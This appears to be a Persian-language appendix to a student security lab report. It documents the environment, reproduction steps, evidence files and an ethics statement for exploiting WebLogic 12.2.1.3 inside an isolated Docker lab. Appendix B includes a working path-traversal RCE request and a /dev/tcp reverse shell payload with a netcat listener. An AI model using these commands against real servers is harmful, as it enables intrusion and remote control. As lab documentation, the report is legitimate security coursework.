# پیوست

## پیوست الف — محیط اجرا و انحراف‌های مستند

| مورد | صورت تمرین | اجرای این گزارش | دلیل |
|---|---|---|---|
| ماشین آزمایش (تمرین ۲) | VM با Docker | container روی Docker هاست، متصل به شبکه‌ی `hw1-isolated` با `--internal` | نبود hypervisor نصب‌شده؛ سنجش ایزوله بودن به‌صورت تجربی انجام شد (هدف به اینترنت دسترسی ندارد) |
| ماشین تحلیل (تمرین ۲) | Kali Linux VM | container از `alpine:3.20` + `nmap`/`netcat`/`curl`/`tcpdump` | همان دلیل؛ مجموعه‌ابزار مورد نیاز تمرین تأمین شد |
| انتشار پورت هدف | `docker compose` پورت 7001 را publish می‌کند | **بدون publish** — دسترسی فقط از داخل شبکه‌ی ایزوله | رعایت دقیق‌تر اصل ایزوله بودن |
| ویندوز / WinDbg (تمرین ۳) | دو VM ویندوز + kernel debugging | اجرا نشد؛ پروتکل کامل ارائه شد | نیازمند دو لایسنس/ایمیج ویندوز و دسترسی GUI؛ خارج از توان این محیط |
| دامپ Stuxnet (امتیازی) | فایل `.vmem` داده می‌شود | فایل موجود نبود؛ پروتکل کامل ارائه شد | — |
| Shodan | حساب کاربری | دو کوئری متنی بدون حساب (سهمیه‌ی بی‌نام محدود است؛ فیلترها نیاز به ورود دارند) | بدون اعتبارنامه؛ صرفاً مشاهده و آمار، مطابق قاعده‌ی تمرین |

## پیوست ب — بازتولیدپذیری تمرین ۲

```bash
# ۱) شبکه ایزوله
sudo docker network create --internal --subnet 10.66.0.0/24 hw1-isolated

# ۲) هدف (WebLogic 12.2.1.3)
sudo docker run -d --name hw1-target --network hw1-isolated \
  --hostname weblogic-target vulhub/weblogic:12.2.1.3-2018

# ۳) ماشین تحلیل
sudo docker run -d --name hw1-attacker --network bridge alpine:3.20 \
  sh -c "apk add --no-cache nmap nmap-scripts netcat-openbsd curl bash tcpdump >/dev/null 2>&1; sleep infinity"
sleep 25 && sudo docker network connect hw1-isolated hw1-attacker

# ۴) اثرانگشت‌گیری
sudo docker exec hw1-attacker nmap -Pn -sV -p7001 -T4 10.66.0.2

# ۵) اثبات RCE
curl -s -o /dev/null -w '%{http_code}\n' \
 'http://10.66.0.2:7001/console/css/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle=com.tangosol.coherence.mvel2.sh.ShellSession(%22java.lang.Runtime.getRuntime().exec(%27touch%20/tmp/proof-14882%27);%22)'
sudo docker exec hw1-target ls -l /tmp/proof-14882

# ۶) شل معکوس
sudo docker exec hw1-attacker sh -c 'rm -f /tmp/f /tmp/shell.log; mkfifo /tmp/f; \
  nohup sh -c "cat /tmp/f | nc -l -p 4444 > /tmp/shell.log 2>&1" >/dev/null 2>&1 &'
# سپس درخواست HTTP با payload:  bash -i >& /dev/tcp/10.66.0.3/4444 0>&1
sudo docker exec hw1-attacker sh -c 'printf "id\nwhoami\nuname -a\n" > /tmp/f'
sudo docker exec hw1-attacker cat /tmp/shell.log

# ۷) پاک‌سازی
sudo docker rm -f hw1-target hw1-attacker && sudo docker network rm hw1-isolated
```

## پیوست ج — فهرست مدارک

| فایل | محتوا |
|---|---|
| `report/evidence/ex2-nmap.txt` | خروجی `nmap -sV` (نسخه WebLogic 12.2.1.3) |
| `report/evidence/ex2-headers.txt` | هدرهای HTTP صفحه‌ی ورود کنسول |
| `report/evidence/ex2-reverse-shell.txt` | ترانسکریپت کامل شل معکوس (`id`, `whoami`, `uname`) |
| `report/evidence/ex2-target-state.txt` | وضعیت هدف پس از بهره‌برداری (فایل اثبات، کاربر سرویس، نسخه‌ی OS) |
| `report/evidence/s_weblogic.html` | نسخه‌ی آرشیوی صفحه‌ی نتیجه‌ی Shodan برای کوئری `weblogic` |
| `report/evidence/s_Oracle+WebLogic.html` | نسخه‌ی آرشیوی صفحه‌ی نتیجه‌ی Shodan برای کوئری `Oracle WebLogic` |
| `report/rev_hw1.c` | نسخه‌ی اصلاح‌شده‌ی `rev.c` (افزودن `WriteFile`) برای تمرین ۳ |

## پیوست د — بیانیه‌ی اخلاقی و رعایت محدوده

- تمام فعالیت‌های بهره‌برداری **فقط** روی سرویس Vulhub در شبکه‌ی Docker ایزوله (`--internal`) انجام شد؛ هدف هیچ مسیر ارتباطی به اینترنت یا شبکه‌ی واقعی نداشت.
- تحلیل Shodan صرفاً **مشاهده و آمار** بود: هیچ اسکن، اتصال، احراز هویت یا تعامل فعالی با هیچ میزبان واقعی انجام نشد. IPهای مشاهده‌شده در این گزارش بازتولید نشده‌اند.
- هیچ بدافزار واقعی دانلود، اجرا یا بازتولید نشد (تمرین Stuxnet فقط در سطح پروتکل تحلیل استاتیک است).
- داده‌های موجود در این گزارش از سیستم شخصی است؛ هیچ داده‌ی سازمانی یا شخص ثالث استفاده نشده است.

## پیوست ه — نسخه‌ی ابزارها

| ابزار | نسخه / منبع |
|---|---|
| MITRE ATT&CK | v20.0 (`attack.mitre.org`، بازیابی ۲۰۲۶-۱۱-۰۱) |
| MITRE D3FEND | فهرست رسمی تکنیک‌ها (`d3fend.mitre.org/ontologies/d3fend.csv`) |
| Docker | 29.9.2 |
| nmap | 7.95 (بسته‌ی Alpine) |
| تصویر هدف | `vulhub/weblogic:12.2.1.3-2018` (Oracle Linux 7.4) |

